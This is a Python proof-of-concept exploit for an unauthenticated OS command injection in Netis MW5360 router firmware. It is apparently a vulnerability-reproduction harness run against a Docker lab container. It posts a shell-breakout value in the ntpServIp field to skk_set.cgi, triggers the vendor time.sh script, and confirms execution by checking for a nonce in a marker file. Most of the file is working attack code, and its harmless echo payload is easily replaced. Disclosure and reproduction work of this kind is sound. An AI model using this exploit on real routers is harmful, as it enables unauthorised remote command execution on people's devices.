#!/usr/bin/env python3
"""VULN-mw5360-34 - Netis Systems MW5360 V1.0.1.7563 unauthenticated OS command
injection via the MIB field ntpServIp, executed by cscripts time.sh (CWE-78).

Vendor /bin/script/*.sh are all symlinks to the vendor ELF /bin/script/cscripts
(MIPS32-LE, uClibc, 173 KB).  Invoked with argv[0] ending in time.sh it runs
call_time (0x412ea0):

    apmib_get(0x16f, &ntpEnabled)     ; 0x412f08  (ntpEnabled)
    apmib_get(0x170, tz_buf)          ; 0x412f1c  (ntpTimeZone)
    apmib_get(0x171, srv_buf)         ; 0x412f30  (ntpServIp, 128-byte string)
    ...
    if (ntpEnabled == 1)              ; 0x4130ac
        RunSystemCmd("ntp -s -z %d -i 5 -h %s &", atoi(tz_buf), srv_buf);  ; 0x4130f0

The ntpServIp value is pasted unquoted into the format string that is handed
to /bin/sh by RunSystemCmd (system()).  The setter is the unauthenticated
skk_set.cgi loop_set write; the skk_set table entry `time_set` calls
time_call (0x41493c) which runs RunSystemCmd("/bin/script/time.sh")
(netis.cgi time_call, skk_set.c line 0x356) right after the write succeeded.

LAB NOTE: inside this Docker lab the vendor ELF /bin/script/time.sh cannot be
executed by /bin/sh (its e_ident[8] is 1 while the qemu-mipsel binfmt magic
requires 0), so the RunSystemCmd call that time_set triggers fails with
exec-format errors.  The PoC therefore invokes the very same vendor script
directly under /qemu-mipsel-static:

    docker exec <container> /hostbin/busybox timeout 15 \
        /qemu-mipsel-static /bin/script/time.sh

which is the same call the vendor time_call (0x41493c) makes via
RunSystemCmd("/bin/script/time.sh").

Checks (all must hold for PASS):
  1. baseline: the marker file does not already contain this run's nonce;
  2. no session: skk_get routerState login_flag=0;
  3. control: benign ntpServIp=time.windows.com -> ["SUCCESS"], time.sh -> no nonce;
  4. control: payload stored via skk_set but time.sh not run -> no nonce;
  4b. skk_get reflects ntpServIp == payload (the field really is oid 0x171);
  5. trigger: ntpServIp = x;echo${IFS}<nonce>>/tmp/r34;# stored via skk_set,
     then time.sh runs -> /tmp/r34 contains exactly the nonce.

Usage:
    python3 poc/vuln-mw5360-34-cmdinj-ntpservip.py --target http://127.0.0.1:56538
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-34-cmdinj-ntpservip.py --target 127.0.0.1 --port 56538
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.parse
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
SET_PATH = "/cgi-bin/skk_set.cgi"
MARKER = "/tmp/r34"
SCRIPT = "/bin/script/time.sh"
QEMU = "/qemu-mipsel-static"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def payload_for(n):
    """ntpServIp payload: break out of `ntp -s -z %d -i 5 -h %s &`."""
    return "x;echo${IFS}" + n + ">" + MARKER + ";#"


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "request failed: %s" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh, timeout=30):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=timeout)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def run_time_sh(container):
    """Lab workaround: run the vendor script under qemu-mipsel-static."""
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "timeout", "15",
                            QEMU, SCRIPT], capture_output=True, timeout=45)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def post_ntp(base, srvip):
    body = urllib.parse.urlencode({"time_set": "1", "ntpEnabled": "1",
                                   "ntpServIp": srvip}).encode()
    return http_request(base + SET_PATH, method="POST",
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        data=body)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def read_marker(container):
    rc, out = dexe(container, "cat %s 2>/dev/null || true" % MARKER)
    return out


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    n = nonce()
    print("target=%s nonce=%s" % (base, n or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # 1) baseline: marker must not already hold this run's nonce
    out = read_marker(container)
    checks.add("baseline: marker does not contain this run's nonce",
               not (n and n in out), "marker=%s content=%r" % (MARKER, out.strip()[:60]))

    # 2) unauthenticated
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated: routerState login_flag=0 (no Cookie sent)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # 3) control: benign ntpServIp (the shipped default)
    st, body = post_ntp(base, "time.windows.com")
    rc, sout = run_time_sh(container)
    out = read_marker(container)
    checks.add("control: benign ntpServIp=time.windows.com -> SUCCESS, time.sh writes no nonce",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4) control: payload stored via skk_set, but time.sh not run yet
    pl = payload_for(n)
    if len(pl) >= 128:
        print("[FAIL] payload too long for the 128-byte ntpServIp field: %d" % len(pl))
        finish("FAIL", "payload too long: %d >= 128" % len(pl))
    st, body = post_ntp(base, pl)
    out = read_marker(container)
    checks.add("control: payload stored in MIB but time.sh not run -> no nonce",
               st == 200 and "SUCCESS" in body and not (n and n in out),
               "HTTP %d body=%r marker=%r" % (st, body.strip()[:40], out.strip()[:40]))

    # 4b) skk_get reflects the stored value (proves the field really is ntpServIp)
    st, body = http_request(base + "/cgi-bin/skk_get.cgi")
    checks.add("ntpServIp in MIB equals the payload (skk_get)",
               ('"ntpServIp":"' + pl + '"') in body,
               "HTTP %d payload_len=%d" % (st, len(pl)))

    # 5) trigger: run time.sh -> ntp -s -z %d -i 5 -h %s & -> injected echo
    rc, sout = run_time_sh(container)
    out = read_marker(container)
    print("time.sh output tail: %r" % sout[-200:])
    checks.add("trigger: time.sh ran the injected command - marker contains the nonce",
               bool(n) and n in out, "marker=%s content=%r" % (MARKER, out.strip()[:80]))

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauth POST %s time_set=1&ntpEnabled=1&ntpServIp=<payload> wrote ntpServIp (oid 0x171) in the MIB; "
          "cscripts time.sh call_time 0x412ea0 built 'ntp -s -z %%d -i 5 -h %%s &' from it and ran it: "
          "marker %s contains the nonce; benign and no-trigger controls wrote no nonce; login_flag=0"
          % (SET_PATH, MARKER))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
